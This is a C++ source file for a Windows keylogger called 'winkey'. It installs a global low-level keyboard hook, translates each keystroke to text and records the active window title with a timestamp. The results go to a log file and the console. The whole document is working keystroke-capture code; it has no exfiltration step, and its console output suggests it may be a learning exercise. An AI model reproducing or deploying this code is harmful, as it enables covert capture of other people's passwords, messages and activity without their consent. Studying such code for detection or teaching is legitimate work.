#include "winkey.hpp"

#pragma comment(lib, "User32.lib")

#define FILENAME "winkey.log"

class duplicated_stream
{
};

static HHOOK g_hHook = NULL;
static wchar_t g_WindowTitle[MAX_PATH];
static std::ofstream g_OutputFile;
static duplicated_stream g_Output;

duplicated_stream& operator <<(duplicated_stream &stream, std::ostream& (*fn)(std::ostream&))
{
	g_OutputFile << fn;
	std::cout << fn;
	return (stream);
}

template<typename T>
	duplicated_stream& operator <<(duplicated_stream &stream, const T &value)
	{
		g_OutputFile << value;
		std::cout << value;
		return (stream);
	}

INT CreateKeyLogger()
{
	g_hHook = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, NULL, 0);
	if (g_hHook == NULL)
	{
		std::cerr << "Failed to install hook procedure." << std::endl;
		return (EXIT_FAILURE);
	}

	g_OutputFile.open(FILENAME, std::fstream::app);
	if (!g_OutputFile)
	{
		std::cerr << "Could not open file." << std::endl;
		return (EXIT_FAILURE);
	}

	return (EXIT_SUCCESS);
}

VOID DestroyKeyLogger()
{
	if (g_hHook)
		UnhookWindowsHookEx(g_hHook);

	if (g_OutputFile.is_open())
		g_OutputFile.close();
}

LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam)
{
	if (nCode == HC_ACTION)
	{
		KBDLLHOOKSTRUCT *pKeyboard = (KBDLLHOOKSTRUCT*)lParam;

		if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN)
		{
			if (HasWindowTitleChanged())
				LogWindow();

			LogKey(pKeyboard);
		}

	}

	return (CallNextHookEx(g_hHook, nCode, wParam, lParam));
}

BOOL HasWindowTitleChanged()
{
	HWND hWindow = GetForegroundWindow();
	if (!hWindow)
		return (false);

	wchar_t buffer[MAX_PATH] = { 0 };
	if (!GetWindowText(hWindow, buffer, _countof(buffer)))
		return (false);

	if (wcscmp(buffer, g_WindowTitle) == 0)
		return (false);

	wcscpy_s(g_WindowTitle, buffer);
	return (true);
}
VOID LogWindow()
{
    SYSTEMTIME time;
    GetSystemTime(&time);

    wchar_t timeString[48] = { 0 };
    GetTimeFormatW(LOCALE_SYSTEM_DEFAULT, TIME_FORCE24HOURFORMAT, &time, L"HH':'mm':'ss", timeString, _countof(timeString));

    wchar_t dateString[48] = { 0 };
    GetDateFormatW(LOCALE_SYSTEM_DEFAULT, 0, &time, L"dd'.'MM'.'yyyy", dateString, _countof(dateString));

    // Convert wide -> UTF-8 before logging
    char timeA[48] = { 0 };
    WideCharToMultiByte(CP_UTF8, 0, timeString, -1, timeA, sizeof(timeA), NULL, NULL);

    char dateA[48] = { 0 };
    WideCharToMultiByte(CP_UTF8, 0, dateString, -1, dateA, sizeof(dateA), NULL, NULL);

    char titleA[MAX_PATH] = { 0 };
    WideCharToMultiByte(CP_UTF8, 0, g_WindowTitle, -1, titleA, sizeof(titleA), NULL, NULL);

    g_Output << "\n[" << dateA << ' ' << timeA << "] - '" << titleA << '\'' << std::endl;
}

BOOL TryLogUnicode(KBDLLHOOKSTRUCT *pKeyboard)
{
	wchar_t keyString[256];
	HKL layout = GetKeyboardLayout(0);

	BYTE keyState[256] = { 0 };
	GetKeyState(VK_CONTROL);
	GetKeyState(VK_SHIFT);
	GetKeyState(VK_MENU);
	GetKeyboardState(keyState);

	int result = ToUnicodeEx(pKeyboard->vkCode, pKeyboard->scanCode, keyState, keyString, _countof(keyString), 2, layout);
	if (result == 0)
		return (false);

	char buffer[10] = { 0 };
	if (!ConvertToUTF8(buffer, keyString[0]))
		return (false);

	if (!IsAllPrintable(buffer, strlen(buffer)))
		return (false);

	g_Output << buffer;
	return (true);
}

BOOL TryLogKey(KBDLLHOOKSTRUCT *pKeyboard)
{
	CHAR keyString[256];

	if (!GetKeyNameTextA((LONG)(pKeyboard->scanCode << 16), keyString, _countof(keyString)))
		return (false);

	g_Output << keyString;
	return (true);
}

VOID LogKey(KBDLLHOOKSTRUCT *pKeyboard)
{
	switch (pKeyboard->vkCode)
	{
		case VK_DELETE:
		case VK_BACK:
		{
			TryLogKey(pKeyboard);
			break;
		}

		case VK_RETURN:
		{
			g_Output << "\\n\n";
			break;
		}

		default:
		{
			BOOL success = TryLogUnicode(pKeyboard);

			if (!success)
				success = TryLogKey(pKeyboard);

			if (!success)
				g_Output << "(unk:vk." << pKeyboard->vkCode << ")";

			break;
		}
	}

	g_Output << std::flush;
}
